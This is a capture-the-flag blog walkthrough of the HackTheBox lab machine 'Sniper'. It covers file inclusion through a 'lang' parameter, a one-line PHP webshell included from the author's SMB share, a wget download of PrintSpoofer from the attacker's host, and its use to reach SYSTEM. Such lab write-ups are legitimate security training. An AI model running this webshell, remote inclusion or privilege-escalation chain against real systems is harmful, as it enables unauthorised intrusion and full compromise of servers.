---
title: "Hackthebox Sniper Walkthrough"
description: "Hackthebox Sniper Walkthrough"
date: 2026-11-17 20:07:24 +0530
categories: [Walkthrough]
tags: [hackthebox,Sniper,Walkthrough,Windows]
image :
    path : /assets/img/sniper/banner.png
---

- Sniper is a Windows Medium Level Machine . a `lang` parameter is vulnerable to local and remote file inclusion , so i host a PHP payload on an SMB share and include it for RCE , landing a shell that has `SeImpersonatePrivilege` which PrintSpoofer turns into SYSTEM .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- nmap .

```
$ nmap -sC -sV -p- 10.129.229.6 --min-rate=5000 -oN sniper.nmap

80/tcp    open  http          Microsoft IIS httpd 10.0
|_http-title: Sniper Co.
135,139,445  rpc / netbios / smb
```

- the site is a corporate page with a blog section , and the blog uses a `lang` parameter to load pages : `/blog/?lang=blog-en.php` . that screams file inclusion .

![](/assets/img/sniper/20251112180658.png)
![](/assets/img/sniper/20251112180712.png)
![](/assets/img/sniper/20251112182601.png)
![](/assets/img/sniper/20251112180725.png)
![](/assets/img/sniper/20251112180814.png)
![](/assets/img/sniper/20251112180852.png)

- i confirm LFI on `lang` , but the usual Linux payloads get nowhere , because this is Windows and i kept forgetting that . i switch to Windows paths and wrappers .

![](/assets/img/sniper/20251112183211.png)
![](/assets/img/sniper/20251112183231.png)
![](/assets/img/sniper/20251112183456.png)
![](/assets/img/sniper/20251112184344.png)

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- the key with Windows is that PHP can include a UNC path . i can't easily capture a hash here , but i can host a PHP file on my own SMB share and have the `lang` parameter include it remotely , which gives me RCE .

![](/assets/img/sniper/20251112222717.png)
![](/assets/img/sniper/20251112222813.png)
![](/assets/img/sniper/20251112222847.png)
![](/assets/img/sniper/20251112222704.png)

```
<?php system($_REQUEST['Archtrmntor']); ?>
```

- including `\\10.10.14.109\share\payload.php` executes my webshell . i confirm code execution with `systeminfo` ( Windows Server 2019 ) and then upgrade to a full reverse shell .

![](/assets/img/sniper/20251112224316.png)
![](/assets/img/sniper/20251112224502.png)
![](/assets/img/sniper/20251113172834.png)
![](/assets/img/sniper/20251113172849.png)

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- first thing on any Windows shell , check my privileges .

```
PS C:\inetpub\wwwroot\blog> whoami /priv
SeImpersonatePrivilege  Impersonate a client after authentication  Enabled
```

- `SeImpersonatePrivilege` is enabled , which is the golden ticket for the "potato" family of attacks . the simplest here is PrintSpoofer . i download it and run it .

```
PS C:\Temp> wget http://10.10.14.109:8000/PrintSpoofer64.exe -o PrintSpoofer64.exe
PS C:\Temp> .\PrintSpoofer64.exe -i -c cmd
[+] Found privilege: SeImpersonatePrivilege
[+] CreateProcessAsUser() OK
C:\Windows\system32> whoami
nt authority\system
```

- that drops me straight to SYSTEM , so both flags are mine .

```
C:\Users\Chris\Desktop> type user.txt
C:\Users\Administrator\Desktop> type root.txt
```

- Sniper done . the intended path involved stealing Chris's creds and a malicious help file , but the `lang` RFI into a SeImpersonate shell plus PrintSpoofer is a clean route to SYSTEM . ippsec's video on this box is well worth a watch for the other techniques .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
